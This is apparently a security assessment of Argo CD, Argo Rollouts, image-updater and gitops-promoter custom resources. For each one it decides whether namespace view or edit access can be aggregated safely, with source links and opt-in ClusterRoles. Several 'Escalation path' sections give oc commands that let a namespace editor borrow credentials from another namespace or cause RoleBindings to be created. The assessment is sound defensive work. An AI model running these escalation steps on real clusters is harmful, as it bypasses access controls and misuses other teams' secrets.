- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/webmetric/webmetric.go#L64-L136
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L968-L986
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L26-L55

## experiments.argoproj.io view

**Decision:** Safe

The status the controller writes only summarizes same-namespace ReplicaSets and Services and child AnalysisRuns (name, phase, message) ([types](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L149-L169)). The spec is author-written: pod templates are equivalent to ReplicaSets, which namespace viewers can already read, and analysis arguments hold only Secret references. No Secret values and no data from other namespaces or cluster scoped resources are copied in. Upstream also aggregates it to `view`.

### Fields

| Field | Purpose | Why safe |
|-------|---------|----------|
| `spec.templates[]` (`name`, `replicas`, `minReadySeconds`, `selector`, `template`, `service`) | ReplicaSets and Services to run | Same-namespace pod templates, equivalent to ReplicaSets viewers can read ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L73-L93)) |
| `spec.duration`, `spec.progressDeadlineSeconds`, `spec.scaleDownDelaySeconds`, `spec.terminate` | Lifecycle controls | Scalars ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L29-L71)) |
| `spec.analyses[]` (`name`, `templateName`, `clusterScope`, `args`, `requiredForCompletion`) | AnalysisRuns to create | Template names and arguments; secret arguments are references only ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L221-L241)) |
| `spec.dryRun[]`, `spec.measurementRetention[]`, `spec.analysisRunMetadata` | Analysis options and metadata for child runs | Author-written ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L62-L70)) |
| `status.phase`, `status.message`, `status.conditions`, `status.availableAt` | Experiment progress | Controller summary of same-namespace objects ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L149-L169)) |
| `status.templateStatuses[]` | Replica counts and ReplicaSet/Service names per template | Same-namespace names and counts ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L149-L169)) |
| `status.analysisRuns[]` | Child AnalysisRun name, phase and message | Names and phases only; measurement values stay in the AnalysisRun ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L149-L169)) |

### Sources

- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L29-L93
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L149-L169
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/experiment_types.go#L221-L241
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L1-L23

## gitcommitstatuses.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [gitcommitstatus_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitcommitstatus_editor_role.yaml#L15-L33), a ClusterRole granting create/delete/get/list/patch/update/watch on `gitcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L41-L42). It covers the same resource and every verb of the static edit role. From source, the controller evaluates `spec.expression` over the referenced PromotionStrategy's status in the same namespace ([controller](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/gitcommitstatus_controller.go#L302-L345)) and upserts CommitStatus objects ([upsert](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/gitcommitstatus_controller.go#L271)), which are posted with the namespace's GitRepository credential.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated editor ClusterRole for `gitcommitstatuses` with the same verbs ([gitcommitstatus_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitcommitstatus_editor_role.yaml#L15-L33)), which rule 3 treats as the upstream opinion that edit access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: gitcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["gitcommitstatuses"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f gitcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user gitcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitcommitstatus_editor_role.yaml#L15-L33
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/gitcommitstatus_controller.go#L302-L345
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/gitcommitstatus_controller.go#L271
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## gitcommitstatuses.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [gitcommitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitcommitstatus_viewer_role.yaml#L15-L29), a ClusterRole granting get/list/watch on `gitcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L41-L42). It covers the same resource and every verb of the static view role.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `gitcommitstatuses` with the same verbs ([gitcommitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitcommitstatus_viewer_role.yaml#L15-L29)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: gitcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["gitcommitstatuses"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f gitcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user gitcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitcommitstatus_viewer_role.yaml#L15-L29
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## gitrepositories.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [gitrepository_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitrepository_editor_role.yaml#L13-L31), a ClusterRole granting create/delete/get/list/patch/update/watch on `gitrepositories` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static edit role. The source also shows an escalation (rule 5.1). In OpenShift GitOps the promoter controller runs in `openshift-gitops`; argocd-operator creates its ClusterRole only for cluster-config instances ([gate](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/role.go#L85-L128)). That ClusterRole reads and updates Secrets and reads Applications in every namespace ([rules](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/policyrules.go#L77-L132)). A namespaced GitRepository may reference a cluster scoped ClusterScmProvider ([enum](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54)), which is resolved by name only ([resolver](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L29-L63)). Its Secret is read from the controller namespace ([secret lookup](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123), [controller namespace](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/cmd/main.go#L126)), and no allow-list restricts which namespaces may use it ([type](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/clusterscmprovider_types.go#L32-L45)). Every promoter object in the namespace that references the GitRepository then acts on the repository named in `spec.github` (or `gitlab`, `forgejo`, `gitea`, `bitbucketCloud`, `azureDevOps`) with that credential, so a namespace editor gains SCM read and write access with a Secret stored in another namespace.

### Escalation path

```shell
# As a user with only namespace edit on "team-a":
oc apply -n team-a -f - <<EOF
apiVersion: promoter.argoproj.io/v1alpha1
kind: GitRepository
metadata:
  name: shared
spec:
  github:
    owner: example-org
    name: platform-config
  scmProviderRef:
    kind: ClusterScmProvider
    name: cluster-github
EOF
# PullRequest, ChangeTransferPolicy, CommitStatus and WebRequestCommitStatus objects in team-a that reference
# "shared" now act on example-org/platform-config with the Secret read from openshift-gitops.
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: gitrepositories.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["gitrepositories"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f gitrepositories.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user gitrepositories.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitrepository_editor_role.yaml#L13-L31
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L29-L63
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/utils/utils.go#L89-L123
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/clusterscmprovider_types.go#L32-L45
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/cmd/main.go#L126
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/gitopspromoter/policyrules.go#L106-L119

## gitrepositories.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [gitrepository_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitrepository_viewer_role.yaml#L13-L27), a ClusterRole granting get/list/watch on `gitrepositories` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static view role. From source, the object holds repository coordinates and a provider reference.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `gitrepositories` with the same verbs ([gitrepository_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitrepository_viewer_role.yaml#L13-L27)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: gitrepositories.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["gitrepositories"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f gitrepositories.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user gitrepositories.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/gitrepository_viewer_role.yaml#L13-L27
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/gitrepository_types.go#L27-L54

## imageupdaters.argocd-image-updater.argoproj.io edit

**Decision:** Escalating

argocd-operator deploys the image updater for an ArgoCD instance with `spec.imageUpdater.enabled`. It binds the controller service account to a Role that reads all Secrets in the Argo CD namespace ([base rules](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/policyrule.go#L645-L661), [RBAC](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/image_updater.go#L184-L241)) and that can update Applications ([manager rules](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/policyrule.go#L734-L800)). ImageUpdater CRs are watched in the Argo CD namespace by default and, for cluster-config instances, in the namespaces listed in `IMAGE_UPDATER_WATCH_NAMESPACES` ([operator](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/image_updater.go#L68-L70), [flags](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/cmd/run.go#L319-L320)). The CR's fields make the controller act beyond the editor's own permissions. (1) It rewrites the spec of matching Applications in the CR's namespace ([list](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/argocd.go#L248-L258), [UpdateSpec](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/argocd.go#L64-L92)), which the cluster-privileged application controller then deploys, so it grants the Application edit escalation without Application edit. (2) `pullSecret` accepts `secret:<namespace>/<name>#<field>` and `pullsecret:<namespace>/<name>` references with any namespace ([parse](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/registry-scanner/pkg/image/credentials.go#L44-L91), [namespace](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/registry-scanner/pkg/image/credentials.go#L169-L200), [fetch](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/registry-scanner/pkg/image/credentials.go#L96-L140)), so a CR in a watched namespace makes the controller read Secrets in the Argo CD namespace. (3) `writeBackConfig.method: git` defaults to `repocreds`, the Argo CD repository credentials from the control-plane namespace ([method](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/argocd.go#L568-L581), [repocreds](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/gitcreds.go#L19-L47)), for the repository named in `writeBackConfig.gitConfig.repository` ([override](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/update.go#L1221-L1224)). That lets the CR author push commits with another namespace's credentials. These are rules 5.1 and 5.2.

### Escalation path

```shell
# openshift-gitops (cluster-config instance) runs the image updater with IMAGE_UPDATER_WATCH_NAMESPACES including
# team-a, and Applications in team-a are managed by that instance. As a user with only namespace edit on "team-a":
oc apply -n team-a -f - <<EOF
apiVersion: argocd-image-updater.argoproj.io/v1alpha1
kind: ImageUpdater
metadata:
  name: write-back
spec:
  writeBackConfig:
    method: git
    gitConfig:
      repository: https://git.example.com/platform/cluster-config
      branch: main
  applicationRefs:
  - namePattern: "*"
    images:
    - alias: app
      imageName: quay.io/example/app
EOF
# The controller commits to platform/cluster-config with the repository credential stored in openshift-gitops.
oc get imageupdater write-back -n team-a -o jsonpath='{.status.recentUpdates}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: imageupdaters.argocd-image-updater.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argocd-image-updater.argoproj.io"]
  resources: ["imageupdaters"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f imageupdaters.argocd-image-updater.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user imageupdaters.argocd-image-updater.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/image_updater.go#L68-L70
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/image_updater.go#L184-L241
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/policyrule.go#L645-L661
- https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/policyrule.go#L734-L800
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/cmd/run.go#L319-L320
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/argocd.go#L248-L258
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/argocd.go#L64-L92
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/registry-scanner/pkg/image/credentials.go#L44-L91
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/registry-scanner/pkg/image/credentials.go#L169-L200
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/registry-scanner/pkg/image/credentials.go#L96-L140
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/argocd.go#L568-L581
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/gitcreds.go#L19-L47
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/update.go#L1221-L1224
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L26-L56
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L175-L228

## imageupdaters.argocd-image-updater.argoproj.io view

**Decision:** Safe

Reading an ImageUpdater triggers no action. The spec is written by editors in the same namespace and holds only selectors, image names, update policies and credential references (strings such as `pullsecret:<ns>/<name>`, or a `secretName`/`key` pair), never credential values ([types](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L26-L372)). The status holds timestamps, counts, the image tags the controller chose for Applications in the CR's own namespace ([Application listing](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/argocd.go#L248-L258)) and conditions ([status types](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L376-L434)). Those tags end up in workloads that namespace viewers can already read, and nothing from other namespaces is copied in.

### Fields

| Field | Purpose | Why safe |
|-------|---------|----------|
| `spec.applicationRefs[]` (`namePattern`, `labelSelectors`, `useAnnotations`) | Selects Applications in the CR's namespace | Patterns and selectors; Applications are listed only in the CR's namespace ([types](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L56-L105), [controller](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/argocd.go#L248-L258)) |
| `spec.applicationRefs[].images[]` (`alias`, `imageName`, `manifestTargets.helm`/`kustomize`/`plugin`) | Images to track and where to write the new tag | Image names and parameter names ([source](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L138-L170), [targets](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L254-L340)) |
| `spec.commonUpdateSettings` and per-ref/per-image overrides (`updateStrategy`, `forceUpdate`, `allowTags`, `ignoreTags`, `pullSecret`, `platforms`) | Tag selection policy and registry credential reference | Policy strings; `pullSecret` is a reference string, not a credential ([source](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L175-L210)) |
| `spec.writeBackConfig` and per-ref overrides (`method`, `gitConfig.repository`, `gitConfig.branch`, `gitConfig.writeBackTarget`, `gitConfig.pullRequest`) | How updates are written back | Method name, repository URL, branch and paths; credentials are referenced, not stored ([source](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L109-L134), [method](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L215-L245)) |
| `spec.imagesVerification` (`enabled`, `cosignKey.secretName`, `cosignKey.key`) | Signature verification | Boolean and a Secret name/key reference ([source](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L347-L372)) |
| `status.observedGeneration`, `status.lastCheckedAt`, `status.lastUpdatedAt` | Reconcile bookkeeping | Integers and timestamps ([source](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L376-L391)) |
| `status.applicationsMatched`, `status.imagesManaged` | Counts | Integers ([source](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L392-L401)) |
| `status.recentUpdates[]` (`alias`, `image`, `newVersion`, `applicationsUpdated`, `updatedAt`, `message`) | Recent tag changes | Image tags written to same-namespace Applications ([source](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L402-L434)) |
| `status.conditions[]` | Reconcile conditions | Controller messages about this CR ([source](https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L408-L412)) |

### Sources

- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L26-L372
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/api/v1alpha1/imageupdater_types.go#L376-L434
- https://github.com/argoproj-labs/argocd-image-updater/blob/be82ec47b21f8ec3c5faa7a22f5c8b3fab222924/pkg/argocd/argocd.go#L248-L258

## namespacemanagements.argoproj.io edit

**Decision:** Escalating

Rule 4: argocd-operator installs [namespacemanagement_editor_role.yaml](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/namespacemanagement_editor_role.yaml#L6-L24) ([kustomization](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/config/rbac/kustomization.yaml#L24-L25)), a ClusterRole granting create/delete/get/list/patch/update/watch on `namespacemanagements` with no aggregation label. The source also shows an escalation (rule 5). When `ALLOW_NAMESPACE_MANAGEMENT_IN_NAMESPACE_SCOPED_INSTANCES` is `true` ([gate](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/namespaceManagement.go#L119-L121), [key](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/common/keys.go#L295)), a NamespaceManagement in namespace X whose `spec.managedBy` names an Argo CD namespace that allow-lists X adds X to that instance's managed namespaces ([reconcile](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/namespaceManagement.go#L22-L111)). The operator then creates Roles and RoleBindings in X for the instance's service accounts ([roles](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/role.go#L108), [rolebindings](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/rolebinding.go#L115)); on OpenShift the application controller Role carries the `admin` rules ([hook](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L91-L110)). It also writes X into the cluster Secret in the Argo CD namespace ([secret.go](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/secret.go#L632), [namespaces](https://github.com/argoproj-labs/argocd-operator/blob/ca634e891f1dd10c5b6202816e6559ec6ad1fbb9/controllers/argocd/secret.go#L741)). A namespace editor cannot create RoleBindings or modify Secrets in another namespace, but through this CR they grant another namespace's service accounts admin rights in X and change the Argo CD instance's cluster Secret (rule 5.1).

### Escalation path

```shell
# ALLOW_NAMESPACE_MANAGEMENT_IN_NAMESPACE_SCOPED_INSTANCES=true; the ArgoCD in "gitops-team" allow-lists "team-*".
# As a user with only namespace edit on "team-a":
oc auth can-i create rolebindings -n team-a     # no
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1beta1
kind: NamespaceManagement
metadata:
  name: delegate
spec:
  managedBy: gitops-team
EOF
# Administrator-side check, run with a separate authorized kubeconfig (the namespace user gets Forbidden):
oc --kubeconfig=admin.kubeconfig get rolebindings -n team-a                   # RoleBindings for the gitops-team Argo CD service accounts
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1beta1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: namespacemanagements.argoproj.io-v1beta1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["namespacemanagements"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f namespacemanagements.argoproj.io-v1beta1-edit-escalating.yaml
oc adm policy add-role-to-user namespacemanagements.argoproj.io-v1beta1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

